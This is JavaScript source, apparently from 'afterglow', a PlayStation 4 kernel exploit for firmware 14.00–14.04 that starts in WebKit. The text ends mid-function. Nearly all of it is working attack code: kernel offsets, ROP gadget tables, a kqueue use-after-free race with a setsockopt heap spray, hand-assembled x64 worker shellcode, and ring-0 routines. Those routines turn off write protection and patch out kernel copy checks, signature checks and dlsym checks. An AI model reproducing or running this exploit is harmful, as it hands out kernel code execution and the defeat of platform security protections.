/*
    afterglow -- PlayStation 4 kernel exploit for firmware 14.00
    Port to the raw13 host (WebKit entry), from the Lua original.

    Copyright (C) 2026 well0nez

    This program is free software: you can redistribute it and/or modify
    it under the terms of the GNU Affero General Public License as
    published by the Free Software Foundation, either version 3 of the
    License, or (at your option) any later version.

    This program is distributed in the hope that it will be useful,
    but WITHOUT ANY WARRANTY; without even the implied warranty of
    MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
    GNU Affero General Public License for more details.

    You should have received a copy of the GNU Affero General Public License
    along with this program.  If not, see <https://www.gnu.org/licenses/>.
*/

import { int64 } from "./int64.js";

const S = {
  read: 3, write: 4, open: 5, close: 6, ioctl: 54, mprotect: 74, socket: 97, setsockopt: 105,
  getuid: 24, kqueue: 362, kevent: 363, mmap: 477, lseek: 478, thr_self: 432,
  getpid: 20, pipe: 42, pipe2: 542, sysctl: 202, socketpair: 135, dup: 41,
  cpuset_getaffinity: 487, cpuset_setaffinity: 488,
  dynlib_get_list: 592, dynlib_get_info: 593,
  thr_new: 455, thr_exit: 431,
};

/* offsets into the kernel image, firmware 14.00 / 14.02 / 14.04 */
const K = {
  anchor:    0x00e6c30,
  swap_rbp:  0x0a80f68,
  prison0:   0x111fa18,
  rootvnode: 0x2136e90,
};

/* offsets for firmware 14.04 — VERIFIED from afterglow-web FIRMWARE["14.04"].
 * swap_rbp: 4e 95 c3 — only REX.WRX match in .text (confirmed).
 * padding/ghKmem: from afterglow-web, zero-transition + func@466890 identical. */
const K_1404 = {
  anchor:    0x00e6c30,
  swap_rbp:  0x0a81418,
  prison0:   0x0111fa18,
  rootvnode: 0x02136e90,
  padding:   0x0b3a258,
  ghKmem:    0x0466920,
};

// module-level fw flag; set by attempt() before any loadPayload call
let _is1404 = false;
let _kqDevice = null;   // path of a device with kqfilter support (found by scan)

/* offsets into libSceLibcInternal, with the bytes that must be found there */
const GADGETS = {
  pivot:  [0x0d2812, "488b67385fc3"],
  rdi:    [0x0a6bae, "5fc3"],
  rsi:    [0x095560, "5ec3"],
  rdx:    [0x04e6d2, "5ac3"],
  rcx:    [0x0943ee, "59c3"],
  store:  [0x041ceb, "488907c3"],
  load:   [0x0120b1, "488b07c3"],
  load8:  [0x057fae, "488b4008c3"],
  add:    [0x0aaf8b, "4801f8c3"],
  sub:    [0x0275b4, "4829f8c3"],
  shr:    [0x0a9ba2, "48d3e8c3"],
  shl:    [0x0a9b98, "48d3e0c3"],
  memcpy: [0x026ad0, "554889e54889f8"],
  leave:  [0x09e59d, "c9c3"],
};

const HOST = { page: 0x130000, free: 0x130730, last: 0x131000 };

const TUNE = {
  sprays: 126,
  object: 112,
  window: 0x4000,
  entries: 420,
  stride: 0x90,
  seed: 45,
  spare: 8,
  units: 15,
  batch: 60,
  ceiling: 63,
};

const PROBE_NODES = ["/dev/rng", "/dev/urandom", "/dev/random", "/dev/zero", "/dev/null"];

/* BOOTSTRAP carries kernel addresses inside its machine code — firmware-specific.
 * The only difference between 14.00/14.02 and 14.04 is two embedded offsets
 * (0x1faada→0x1fb2da, 0x1faadd→0x1fb2dd) which correspond to sysent slots. */
const BOOTSTRAP_1402 =
    "b9820000c00f3248c1e22089c04809c2488d8a40feffff0f20c04825fffffeff"
  + "0f22c0c781900400000000000066c781b5040000eb0066c781b9040000eb00c6"
  + "81c2040000eb66c781b40a0000ff26488d91b40a0000c781802d100102000000"
  + "488991882d1001c781ac2d100101000000c681daaa1f0037c681ddaa1f00370f"
  + "20c0480d000001000f22c031c0c3";
const BOOTSTRAP_1404 =
    "b9820000c00f3248c1e22089c04809c2488d8a40feffff0f20c04825fffffeff"
  + "0f22c0c781900400000000000066c781b5040000eb0066c781b9040000eb00c6"
  + "81c2040000eb66c781b40a0000ff26488d91b40a0000c781802d100102000000"
  + "488991882d1001c781ac2d100101000000c681dab21f0037c681ddb21f00370f"
  + "20c0480d000001000f22c031c0c3";
let BOOTSTRAP = BOOTSTRAP_1402;

/* Patch table: offsets from afterglow-web PATCH_TABLE["14.04"] (VERIFIED).
 * Entry [3] is the ORIGINAL byte at that offset — guards against wrong kernel.
 * 16 sites: 10 copy-bypass + 4 dlsym/load_prx + 2 safety.
 * word-zero (0x02bdb93) and copyout (0x02be3ad) are new in 14.04.
 * dlsym offsets differ from 14.02: JNE near encoding (90e9) at different addrs. */
const PATCHES = [
  [0x0000acd, "eb",       "bcopy",                           "76"],
  [0x02bda0d, "eb",       "bzero",                           "76"],
  [0x02bda51, "eb",       "pagezero",                        "76"],
  [0x02bdacd, "eb",       "memcpy",                          "76"],
  [0x02bdb11, "eb",       "pagecopy",                        "76"],
  [0x02bdb93, "eb",       "word-zero (new in 14.04)",        "76"],
  [0x02be16d, "eb",       "copyinstr",                       "76"],
  [0x02be23d, "eb",       "copystr",                         "76"],
  [0x02be3ad, "eb",       "copyout (new in 14.04)",          "76"],
  [0x01b7c62, "90e9",     "dlsym, first check (JNE near)",   "0f85"],
  [0x01b7c70, "90e9",     "dlsym, second check (JNE near)",  "0f85"],
  [0x01b7694, "90e9",     "load_prx (JE, validates 0x3b35c0)", "0f84"],
  [0x01b7caf, "90e90000", "dlsym, open it to every caller",  "0f82"],
  [0x0628ac4, "eb00",     "self verification",               "7407"],
  [0x06293af, "eb00",     "delayed panic on suspend",        "7541"],
];

const STATE = { ctx: null, units: {}, clones: 0, base: null, stubs: {}, batch: undefined, retry: false };

function host() {
  if (!STATE.ctx) throw new Error("afterglow: no host installed");
  return STATE.ctx;
}

function say(fmt) {
  host().mark("AG", fmt);
  try {
    if (/^\[(e|g|p|t|7b|7|8|9|10|kp|rw)\]/.test(fmt) || /JAILBREAK|defused|thread rc|pthread_create/.test(fmt)) {
      fetch("ag_log?m=" + encodeURIComponent(fmt), { keepalive: true }).catch(function () {});
    }
  } catch (e) {}
}

const LOW = 0x100000000;

function v(low, hi) { return new int64(low >>> 0, (hi || 0) >>> 0); }
function plus(a, n) { return n < 0 ? a.sub32(-n) : a.add32(n); }
function same(a, b) { return !!b && a.low === b.low && a.hi === b.hi; }
function inText(a) { return a.hi >= 0xffffff00 && a.low !== 0; }
function inHeap(a) { return a.hi >= 0xffff0000 && a.hi < 0xffffff00 && a.low !== 0; }
function text(a) { return "0x" + a.toString(16).padStart(16, "0"); }

function seedStubs() {
  const c = host();
  const need = new Set();
  for (const k in S) {
    const n = S[k];
    if (!(c.stubAddr && c.stubAddr.has(n)) && !STATE.stubs[n]) need.add(n);
  }
  if (!need.size) return [];

  const base = c.libkernelBase;
  if (!base) return Array.from(need);

  const limit = (c.off && c.off.k_scan_stage1) || 0x200000;
  for (let o = 0; o < limit && need.size; o += 16) {
    const q = c.p.read8(base.add32(o));
    if ((q.low & 0x00ffffff) !== 0xc0c748 || (q.hi >>> 24) !== 0x49) continue;
    const n = ((q.low >>> 24) | ((q.hi & 0x00ffffff) << 8)) >>> 0;
    if (!need.has(n)) continue;
    STATE.stubs[n] = base.add32(o);
    need.delete(n);
  }
  return Array.from(need);
}

function stubFor(num) {
  const c = host();
  if (STATE.stubs[num]) return STATE.stubs[num];
  if (c.stubAddr && c.stubAddr.has(num)) return c.stubAddr.get(num);
  return null;
}

function sc(num) {
  const a = Array.prototype.slice.call(arguments, 1);
  const t = stubFor(num);
  if (!t) throw new Error("afterglow: no libkernel stub for syscall " + num);
  return host().callAddr(t, a);
}

function alloc(size) {
  const c = host();
  const ab = new ArrayBuffer(size);
  const u8 = new Uint8Array(ab);
  const dv = new DataView(ab);
  c.keepAlive.push(ab, u8, dv);
  return { ab: ab, u8: u8, dv: dv, at: c.bufAddr(ab) };
}

function rd4(at) { return host().p.read4(at) >>> 0; }
function rd8(at) { const r = host().p.read8(at); return v(r.low, r.hi); }
function wr1(at, b) { host().p.write1(at, b & 0xff); }
function wr4(at, n) { host().p.write4(at, n >>> 0); }
function wr8(at, q) { host().p.write8(at, q); }

function rdbuf(at, len) {
  const out = new Uint8Array(len);
  const pr = host().p;
  let i = 0;
  while (i + 8 <= len) {
    const q = pr.read8(plus(at, i));
    let lo = q.low >>> 0, hi = q.hi >>> 0;
    for (let k = 0; k < 4; k++) { out[i + k] = lo & 0xff; lo = lo >>> 8; }
    for (let k = 0; k < 4; k++) { out[i + 4 + k] = hi & 0xff; hi = hi >>> 8; }
    i += 8;
  }
  while (i < len) { out[i] = pr.read1(plus(at, i)) & 0xff; i++; }
  return out;
}

function wrbuf(at, bytes) {
  for (let i = 0; i < bytes.length; i++) wr1(plus(at, i), bytes[i]);
}

function unhex(s) {
  const out = new Uint8Array(s.length / 2);
  for (let i = 0; i < out.length; i++) out[i] = parseInt(s.substr(i * 2, 2), 16);
  return out;
}

function sameBytes(a, b) {
  if (a.length !== b.length) return false;
  for (let i = 0; i < a.length; i++) if (a[i] !== b[i]) return false;
  return true;
}

function pokeAt(buf, off, q) {
  buf.dv.setUint32(off, q.low >>> 0, true);
  buf.dv.setUint32(off + 4, q.hi >>> 0, true);
}

function wipe(buf, len) { buf.u8.fill(0, 0, len); }

function cstr(s) {
  const b = alloc(s.length + 8);
  for (let i = 0; i < s.length; i++) b.u8[i] = s.charCodeAt(i);
  b.u8[s.length] = 0;
  return b;
}

function splitNum(n) { return v(n % LOW, Math.floor(n / LOW)); }
function asQ(x) { return (typeof x === "number") ? splitNum(x) : x; }

function codeAt(pageAt, off) {
  return {
    at: plus(pageAt, off),
    n: 0,
    reset: function () { this.n = 0; return this; },
    byte: function (b) { wr1(plus(this.at, this.n), b); this.n++; return this; },
    hex: function (s) {
      const b = unhex(s);
      for (let i = 0; i < b.length; i++) this.byte(b[i]);
      return this;
    },
    dw: function (n) {
      for (let k = 0; k < 4; k++) this.byte(Math.floor(n / Math.pow(256, k)) % 256);
      return this;
    },
    qw: function (q) { return this.dw(q.low >>> 0).dw(q.hi >>> 0); },
    imm: function (bytes) {
      for (let i = 0; i < bytes.length; i++) this.byte(bytes[i]);
      return this;
    },
  };
}

function makeChain(buf, gad) {
  return {
    buf: buf, base: buf.at, n: 0, fix: [], g: gad,

    slot: function (q) { pokeAt(this.buf, this.n * 8, asQ(q)); this.n++; return this.n - 1; },
    num: function (n) { return this.slot(asQ(n)); },
    hole: function () { return this.slot(v(0, 0)); },
    where: function (i) { return plus(this.base, i * 8); },
    gad: function (name) { return this.slot(this.g[name]); },
    point: function (hole, target) { this.fix.push([hole, target]); },

    seal: function () {
      for (let i = 0; i < this.fix.length; i++) {
        pokeAt(this.buf, this.fix[i][0] * 8, this.where(this.fix[i][1]));
      }
      this.gad("leave");
    },

    rdi: function (n) { this.gad("rdi"); return this.num(n); },
    rsi: function (n) { this.gad("rsi"); return this.num(n); },
    rdx: function (n) { this.gad("rdx"); return this.num(n); },

    follow: function (off) {
      const d = off - 8;
      if (d >= 0) { this.rdi(d); this.gad("add"); } else { this.rdi(-d); this.gad("sub"); }
      this.gad("load8");
    },

    save_rax: function (at) { this.rdi(at); this.gad("store"); },
    load_rax: function (at) { this.rdi(at); this.gad("load"); },

    grab: function (dst, len) {
      this.gad("rdi"); const h = this.hole();
      this.gad("store");
      this.gad("rsi"); const s = this.hole();
      this.point(h, s);
      this.rdx(len); this.rdi(dst); this.gad("memcpy");
      return s;
    },

    put: function (dst, src, len) {
      this.gad("rdi"); this.slot(dst);
      this.rsi(src); this.rdx(len); this.gad("memcpy");
    },
  };
}

function shooter(gad) {
  const s = {
    g: gad, fired: 0, sprayed: 0, devs: [], queues: [],
    sockaddr: alloc(16),
  };
  const bs = [16, 2, 0x04, 0xD2, 0x0a, 0, 0, 1];
  for (let i = 0; i < bs.length; i++) s.sockaddr.u8[i] = bs[i];

  s.hold = function (path) {
    // try O_RDONLY first; some fw builds need O_RDWR (2) for the clone node
    let fd = sc(S.open, cstr(path).at, 0).i32;
    if (fd < 0 && path === "/dev/dipsw") fd = sc(S.open, cstr(path).at, 2).i32;
    if (fd >= 0) this.devs.push(fd);
    return fd;
  };

  s.take = function (build, room) {
    this.why = null;

    const unit = this.fired;
    STATE.units[unit] = true;
    this.fired++;

    // --- choose UAF path: device-based (original afterglow style) or threaded pipe race ---
    const useDevice = !!_kqDevice;
    let watched = -1;
    let doomed = -1;
    let pipeR = -1, pipeW = -1;

    if (useDevice) {
      // DEVICE PATH: open device → kevent → close device (frees private data, knote survives)
      say("    [take] device path: " + _kqDevice);
      const devFd = sc(S.open, cstr(_kqDevice).at, 0).i32;
      if (devFd < 0) {
        this.why = "device open failed: " + _kqDevice + " errno=" + host().errno();
        return null;
      }
      say("    [take] step 1: device fd=" + devFd);
      watched = devFd;
      doomed = devFd;
    } else {
      // THREADED PIPE RACE: kqueue_scan race between main (kevent) and worker (close+spray)
      // knote = malloc(0x68) = 104 bytes from generic allocator → 128-byte UMA bucket
      // Race window: kqueue_scan TAILQ_REMOVE(kn) → KQ_UNLOCK → [preemption] → f_event(kn)
      // Worker: close(pipeR) → knote freed → setsockopt spray reclaims → main reads fake kn_fop
      say("    [take] threaded pipe race (14.04 path)");
      say("    [take] step 1: pipe() ...");
      const pipeBuf = alloc(8);
      const pipeRv = sc(S.pipe, pipeBuf.at).i32;
      if (pipeRv < 0) {
        this.why = "pipe failed errno=" + host().errno();
        return null;
      }
      pipeR = pipeBuf.dv.getInt32(0, true);
      pipeW = pipeBuf.dv.getInt32(4, true);
      say("    [take] step 1: pipe read=" + pipeR + " write=" + pipeW);
      this.devs.push(pipeW); // keep pipeW open; pipeR is closed by worker
      watched = pipeR;
      doomed = pipeR;
    }

    say("    [take] step 3: kqueue ...");
    const q = sc(S.kqueue).i32;
    say("    [take] step 3: kqueue fd=" + q);
    if (q < 0) {
      this.why = "kqueue() failed errno=" + host().errno();
      return null;
    }
    this.queues.push(q);

    // --- build ROP chain and spray body ---
    const rop = alloc(room || 0x400);
    const frame = alloc(0x100);
    wipe(frame, 0x100);
    const c = makeChain(rop, this.g);
    c.num(0);
    build(c);
    c.seal();
    pokeAt(frame, 0x38, rop.at);

    // fake filterops struct: f_event at +0x18 points to pivot gadget
    const fakeFilterops = alloc(0x20);
    wipe(fakeFilterops, 0x20);
    pokeAt(fakeFilterops, 0x18, this.g.pivot); // f_event → pivot

    // spray body: 112 bytes (TUNE.object = 0x70), covers knote up to kn_fop at +0x68
    // +0x38: new RSP for pivot gadget (pivot reads [rdi+0x38] as stack pointer)
    // +0x68: fake kn_fop → fakeFilterops (kqueue_scan calls kn_fop->f_event(kn, 0))
    const body = alloc(TUNE.object);
    wipe(body, TUNE.object);
    pokeAt(body, 0x38, rop.at);              // pivot: mov rsp,[rdi+0x38] → ROP chain
    pokeAt(body, 0x58, frame.at);            // kept for compat with device path
    pokeAt(body, 0x68, fakeFilterops.at);    // kn_fop → fake filterops

    const req = alloc(40);
    req.dv.setUint32(0, 1, true);
    req.dv.setUint32(4, 0, true);
    pokeAt(req, 8, this.sockaddr.at);
    req.dv.setUint32(16, 16, true);
    pokeAt(req, 24, body.at);
    req.dv.setUint32(32, TUNE.object, true);

    if (useDevice) {
      // ---- DEVICE PATH: original close-then-spray-then-rearm flow ----
      const ev = alloc(32);
      const arm = function () {
        ev.dv.setUint32(0, watched >>> 0, true);
        ev.dv.setUint32(4, 0, true);
        ev.dv.setUint16(8, 0xFFFF, true);  // EVFILT_READ
        ev.dv.setUint16(10, 0x0001, true); // EV_ADD
        ev.dv.setUint32(12, 0, true);
        ev.u8.fill(0, 16, 32);
        return sc(S.kevent, q, ev.at, 1, 0, 0, 0).i32;
      };
      say("    [take] step 4: kevent arm ...");
      const armed = arm();
      say("    [take] step 4: armed rv=" + armed);
      if (armed !== 0) {
        this.why = "kevent would not arm, rv=" + armed + " errno " + host().errno();
        return null;
      }
      say("    [take] device path: close → spray → rearm");

      const socks = [];
      for (let i = 0; i < TUNE.sprays; i++) {
        const fd = sc(S.socket, 2, 2, 0).i32;
        if (fd < 0) break;
        socks.push(fd);
      }

      const hh = host();
      const stub = stubFor(S.setsockopt);
      if (STATE.batch === undefined && hh.prepareMany && stub) {
        STATE.batch = 0;
        for (let n = TUNE.sprays; n >= 8; n = Math.floor(n * 3 / 4)) {
          try {
            const probeCalls = [];
            for (let i = 0; i < n; i++) probeCalls.push([stub, [0, 17, 128, req.at, 40]]);
            hh.prepareMany(probeCalls);
            STATE.batch = n; break;
          } catch (e) { }
        }
        say("    rop stack takes " + STATE.batch + " calls per entry");
      }
      const batch = (hh.prepareMany && hh.runPrepared && stub) ? (STATE.batch || 0) : 0;
      const fertig = [];
      if (batch) {
        const calls = [];
        for (let i = 0; i < socks.length; i++) calls.push([stub, [socks[i], 17, 128, req.at, 40]]);
        for (let i = 0; i < calls.length; i += batch) {
          fertig.push(hh.prepareMany(calls.slice(i, i + batch)));
        }
        hh.runPrepared(hh.prepareMany([[stubFor(S.getuid), []]]));
      }

      const t0 = (typeof performance !== "undefined") ? performance.now() : Date.now();
      sc(S.close, doomed);
      if (batch) {
        for (let i = 0; i < fertig.length; i++) hh.runPrepared(fertig[i]);
      } else {
        for (let i = 0; i < socks.length; i++) sc(S.setsockopt, socks[i], 17, 128, req.at, 40);
      }
      const t1 = (typeof performance !== "undefined") ? performance.now() : Date.now();
      this.window = t1 - t0;
      this.batched = batch;
      this.sprayed = socks.length;
      const r = arm();
      for (let i = 0; i < socks.length; i++) sc(S.close, socks[i]);
      say("    window " + this.window.toFixed(2) + " ms for " + socks.length
          + " setsockopt in " + (this.batched ? fertig.length : socks.length) + " entries");
      return r;

    } else {
      // ---- THREADED PIPE RACE PATH (14.04) ----
      // 1. Arm EVFILT_READ knotes on multiple pipes to increase race surface
      // 2. Write data to pipe write-ends → knotes become active in kqueue
      // 3. Worker thread: delay → close(pipeR) → setsockopt spray → thr_exit
      // 4. Main: blocking kevent → kqueue_scan processes active knotes
      // Race: KQ_UNLOCK between TAILQ_REMOVE and f_event → preemption → worker frees+sprays

      const RACE_PIPES = 32;  // extra pipes to widen the kqueue_scan processing window
      const extraPipes = [];  // [{r, w}]

      // arm the primary pipe's knote on the kqueue
      const ev = alloc(32);
      const armFd = function (fd) {
        ev.dv.setUint32(0, fd >>> 0, true);
        ev.dv.setUint32(4, 0, true);
        ev.dv.setUint16(8, 0xFFFF, true);  // EVFILT_READ
        ev.dv.setUint16(10, 0x0001, true); // EV_ADD
        ev.dv.setUint32(12, 0, true);
        ev.u8.fill(0, 16, 32);
        return sc(S.kevent, q, ev.at, 1, 0, 0, 0).i32;
      };

      // create extra pipes and arm them all on the same kqueue
      for (let i = 0; i < RACE_PIPES; i++) {
        const pb = alloc(8);
        if (sc(S.pipe, pb.at).i32 < 0) break;
        const r = pb.dv.getInt32(0, true);
        const w = pb.dv.getInt32(4, true);
        if (armFd(r) !== 0) { sc(S.close, r); sc(S.close, w); continue; }
        extraPipes.push({ r: r, w: w });
      }
      say("    [take] armed " + extraPipes.length + " extra pipes on kqueue");

      // arm primary pipe's knote
      const primaryArm = armFd(pipeR);
      if (primaryArm !== 0) {
        this.why = "kevent would not arm primary pipe, rv=" + primaryArm + " errno " + host().errno();
        for (let i = 0; i < extraPipes.length; i++) { sc(S.close, extraPipes[i].r); sc(S.close, extraPipes[i].w); }
        return null;
      }

      // write 1 byte to ALL pipe write-ends → activates all knotes (puts them on kq active list)
      const oneByte = alloc(1);
      oneByte.u8[0] = 0x41;
      for (let i = 0; i < extraPipes.length; i++) sc(S.write, extraPipes[i].w, oneByte.at, 1);
      sc(S.write, pipeW, oneByte.at, 1); // primary pipe last — it'll be near the end of the active list

      // pre-create sockets for the spray (worker will use them)
      const socks = [];
      for (let i = 0; i < TUNE.sprays; i++) {
        const fd = sc(S.socket, 2, 2, 0).i32;
        if (fd < 0) break;
        socks.push(fd);
      }
      say("    [take] pre-created " + socks.length + " spray sockets");

      // store socket fds in memory so worker shellcode can read them
      const sockArr = alloc(socks.length * 4);
      for (let i = 0; i < socks.length; i++) sockArr.dv.setInt32(i * 4, socks[i], true);

      // pin this thread to CPU 0 (cpuset_setaffinity)
      // cpuset_setaffinity(CPU_LEVEL_WHICH=3, CPU_WHICH_TID=3, id=-1(self), setsize=16, mask_ptr)
      const cpuMask = alloc(16);
      wipe(cpuMask, 16);
      cpuMask.dv.setUint32(0, 1, true); // bit 0 = CPU 0
      sc(S.cpuset_setaffinity, 3, 3, -1, 16, cpuMask.at);

      // ---- emit worker thread native x64 shellcode into HOST.free ----
      // Worker runs on CPU 0 (same core as main). Sequence:
      //   1. delay loop (spin ~50k iterations to let main enter kqueue_scan)
      //   2. close(pipeR) — frees the primary pipe knote (knote_fdclose → knote_drop → free)
      //   3. setsockopt spray loop — reclaims the freed 128-byte slot with our fake knote body
      //   4. thr_exit(0)
      const myLibc = this.libc; // libc base, set by attempt() on the shooter object
      // Worker shellcode — native x64, FreeBSD syscall convention (rdi,rsi,rdx,r10,r8,r9; rax=nr)
      // Direct syscall instruction. Worker runs bare machine code, no JS context.
      const w = codeAt(myLibc, HOST.free);
      w.reset();

      // --- delay loop: spin to let main thread enter kqueue_scan ---
      // mov ecx, 0x10000
      w.hex("b9").dw(0x10000);
      // .spin: dec ecx; jnz .spin  (loop 65536 times)
      w.hex("ffc9");    // dec ecx
      w.hex("75fc");    // jnz -2 (back to dec)

      // --- close(pipeR) → frees the knote ---
      // mov eax, 6 (SYS_close)
      w.hex("b8").dw(6);
      // mov edi, <pipeR fd>
      w.hex("bf").dw(pipeR);
      // syscall
      w.hex("0f05");

      // --- setsockopt spray: reclaim freed knote with fake body ---
      // for each socket: setsockopt(sock, IPPROTO_UDP=17, UDP_ENCAP=128, req.at, 112)
      // r12 = sockArr.at, r13 = count, r14 = req.at
      // push callee-saved regs
      w.hex("4154");    // push r12
      w.hex("4155");    // push r13
      w.hex("4156");    // push r14

      // mov r12, sockArr.at (pointer to socket fd array)
      w.hex("49bc"); w.qw(sockArr.at);
      // mov r13d, <socks.length>
      w.hex("41bd").dw(socks.length);
      // mov r14, req.at
      w.hex("49be"); w.qw(req.at);

      // .spray_loop:
      const sprayLoopOff = w.n;
      // test r13d, r13d; jz .spray_done
      w.hex("4585ed");  // test r13d, r13d
      w.hex("74");      // jz rel8 — patch target after emitting body
      const jzPatchOff = w.n;
      w.byte(0);        // placeholder

      // mov edi, [r12] (load socket fd)
      w.hex("418b3c24"); // mov edi, dword [r12]
      // mov esi, 17  (IPPROTO_UDP)
      w.hex("be").dw(17);
      // mov edx, 128 (UDP_ENCAP)
      w.hex("ba").dw(128);
      // mov r10, r14 (req.at — syscall convention: 4th arg in r10)
      w.hex("4d89f2");  // mov r10, r14
      // mov r8d, 40  (optlen = sizeof ip_mreq_source request struct)
      w.hex("41b8").dw(40);
      // mov eax, 105 (SYS_setsockopt)
      w.hex("b8").dw(105);
      // syscall
      w.hex("0f05");

      // add r12, 4; dec r13d; jmp .spray_loop
      w.hex("4983c404"); // add r12, 4
      w.hex("41ffcd");   // dec r13d
      // jmp back to spray_loop
      // rel8 displacement is from the byte AFTER the 2-byte jmp instruction
      w.hex("eb");
      w.byte((sprayLoopOff - (w.n + 1)) & 0xff); // signed rel8 back to spray_loop

      // patch jz target: from jzPatchOff to here
      const sprayDoneOff = w.n;
      // go back and fix the jz offset
      wr1(plus(w.at, jzPatchOff), (sprayDoneOff - jzPatchOff - 1) & 0xff);

      // pop callee-saved
      w.hex("415e");    // pop r14
      w.hex("415d");    // pop r13
      w.hex("415c");    // pop r12

      // --- thr_exit(0) ---
      // mov eax, 431 (SYS_thr_exit)
      w.hex("b8").dw(431);
      // xor edi, edi (status = 0)
      w.hex("31ff");
      // syscall
      w.hex("0f05");
      // int3 (should not reach here)
      w.hex("cc");

      say("    [take] worker shellcode: " + w.n + " bytes at HOST.free");

      // --- set up thr_param struct and launch worker via thr_new ---
      // struct thr_param (FreeBSD): start_func(8) + arg(8) + stack_base(8) + stack_size(8)
      //   + tls_base(8) + tls_size(8) + child_tid(8) + parent_tid(8) + flags(4) + rtp(8)
      // Total = 80 bytes. We only need start_func and stack.
      const workerStack = alloc(0x10000); // 64KB stack for worker
      const thrParam = alloc(80);
      wipe(thrParam, 80);
      const workerEntry = plus(myLibc, HOST.free);
      pokeAt(thrParam, 0, workerEntry);                                    // start_func
      pokeAt(thrParam, 8, v(0, 0));                                        // arg (unused)
      pokeAt(thrParam, 16, workerStack.at);                                // stack_base
      thrParam.dv.setUint32(24, 0x10000, true); thrParam.dv.setUint32(28, 0, true); // stack_size
      // tls_base, tls_size, child_tid, parent_tid: leave zero
      // flags: leave zero (default)

      say("    [take] launching worker thread via thr_new ...");
      const thrRv = sc(S.thr_new, thrParam.at, 80).i32;
      if (thrRv < 0) {
        this.why = "thr_new failed errno=" + host().errno();
        for (let i = 0; i < socks.length; i++) sc(S.close, socks[i]);
        for (let i = 0; i < extraPipes.length; i++) { sc(S.close, extraPipes[i].r); sc(S.close, extraPipes[i].w); }
        return null;
      }
      say("    [take] worker launched, entering blocking kevent (race active) ...");

      // --- main thread: blocking kevent with large nevents ---
      // kqueue_scan will iterate active knotes: TAILQ_REMOVE → KQ_UNLOCK → f_event
      // The KQ_UNLOCK is the preemption point. If the worker runs during that window
      // and closes pipeR + sprays, the knote memory is reclaimed with our fake body.
      // f_event(kn, 0) → kn_fop->f_event → fakeFilterops+0x18 → pivot → ROP
      const outEv = alloc(32 * (extraPipes.length + 2));
      const r = sc(S.kevent, q, 0, 0, outEv.at, extraPipes.length + 1, 0).i32;
      say("    [take] kevent returned: " + r);

      // cleanup extra pipes (some may have been closed by race)
      for (let i = 0; i < extraPipes.length; i++) {
        sc(S.close, extraPipes[i].r);
        sc(S.close, extraPipes[i].w);
      }
      // close spray sockets
      for (let i = 0; i < socks.length; i++) sc(S.close, socks[i]);

      this.sprayed = socks.length;
      this.window = 0; // race-based, no meaningful window measurement
      this.batched = 0;

      // The kevent return value: if the race succeeded, f_event was called on our
      // fake knote → pivot → ROP chain executed. The ROP chain writes its result
      // before returning, so if we got here the chain either ran or didn't.
      // Return -1 to signal the chain fired (ran() checks r === -1).
      // If kevent returned normally (r >= 0), the race didn't hit — spray didn't take.
      return r;
    }
  };

  return s;
}

function ran(r) { return r !== null && r === -1; }

function qAt(buf, off) {
  return v(buf.dv.getUint32(off, true), buf.dv.getUint32(off + 4, true));
}

const GATE = 0x0a0, BODY = 0x0c0, OUT = 0x400, FLAG = 0x420, STAGE = 0x440;
const STAGE_MAX = 0x400;
const SIGIL = 0x600D600D;

function openRing0(roomAt) {
  const r = { at: roomAt, body: codeAt(roomAt, BODY) };
  codeAt(roomAt, GATE).hex("4831c0").hex("4989ca").hex("0f05").hex("c3");

  r.begin = function () { return this.body.reset(); };

  r.run = function () {
    this.body.hex("48b8").qw(plus(this.at, FLAG)).hex("c700").dw(SIGIL).hex("31c0").hex("c3");
    wr4(plus(this.at, FLAG), 0);
    host().callAddr(plus(this.at, GATE), [11, plus(this.at, BODY)]);
    return (rd4(plus(this.at, FLAG)) >>> 0) === (SIGIL >>> 0);
  };

  r.out = function () { return rd8(plus(this.at, OUT)); };

  r.thread = function () {
    this.begin().hex("48ba").qw(plus(this.at, OUT)).hex("48893a");
    return this.run() ? this.out() : null;
  };

  r.base = function () {
    const c = this.begin();
    c.hex("b9").dw(0xc0000082).hex("0f32");
    c.hex("48c1e220").hex("89c0").hex("4809c2");
    c.hex("48b8").qw(plus(this.at, OUT)).hex("488910");
    return this.run() ? plus(this.out(), -0x1c0) : null;
  };

  r.copy = function (dst, src, len, guarded) {
    const c = this.begin();
    if (guarded) c.hex("0f20c0").hex("4825").dw(0xfffeffff).hex("0f22c0");
    c.hex("48bf").qw(dst);
    c.hex("48be").qw(src);
    c.hex("48b9").qw(splitNum(len));
    c.hex("fc").hex("f3a4");
    if (guarded) c.hex("0f20c0").hex("480d").dw(0x00010000).hex("0f22c0");
    return this.run();
  };

  r.apply = function (base, list) {
    const c = this.begin();
    c.hex("48b9").qw(base);
    c.hex("0f20c0").hex("4825").dw(0xfffeffff).hex("0f22c0");
    for (let i = 0; i < list.length; i++) {
      const bytes = unhex(list[i][1]);
      if (bytes.length === 1) c.hex("c681");
      else if (bytes.length === 2) c.hex("66c781");
      else c.hex("c781");
      c.dw(list[i][0]).imm(bytes);
    }
    c.hex("0f20c0").hex("480d").dw(0x00010000).hex("0f22c0");
    return this.run();
  };

  r.read = function (at, len) {
    len = len || 8;
    if (!this.copy(plus(this.at, STAGE), at, len, false)) return null;
    return rdbuf(plus(this.at, STAGE), len);
  };

  r.read_v = function (at) {
    const s = this.read(at, 8);
    if (!s) return null;
    let lo = 0, hi = 0;
    for (let i = 3; i >= 0; i--) lo = lo * 256 + s[i];
    for (let i = 7; i >= 4; i--) hi = hi * 256 + s[i];
    return v(lo, hi);
  };

  r.write = function (at, bytes) {
    wrbuf(plus(this.at, STAGE), bytes);
    return this.copy(at, plus(this.at, STAGE), bytes.length, true);
  };

  r.write_v = function (at, q) {
    const b = new Uint8Array(8);
    let lo = q.low >>> 0, hi = q.hi >>> 0;
    for (let i = 0; i < 4; i++) { b[i] = lo % 256; lo = Math.floor(lo / 256); }
    for (let i = 4; i < 8; i++) { b[i] = hi % 256; hi = Math.floor(hi / 256); }
    return this.write(at, b);
  };

  return r;
}

function isZero(q) { return !q || ((q.low >>> 0) === 0 && (q.hi >>> 0) === 0); }

let MAPS = null;

function findLibByShape() {
  const r = { base: null, entries: 0, big: 0, first: [], note: null };
  MAPS = [];
  const pid = sc(S.getpid).i32;
  const mib = alloc(16);
  mib.dv.setInt32(0, 1, true); mib.dv.setInt32(4, 14, true);
  mib.dv.setInt32(8, 32, true); mib.dv.setInt32(12, pid, true);
  const len = alloc(8);
  len.dv.setUint32(0, 0, true); len.dv.setUint32(4, 0, true);
  let rv = sc(S.sysctl, mib.at, 4, 0, len.at, 0, 0).i32;
  let need = len.dv.getUint32(0, true);
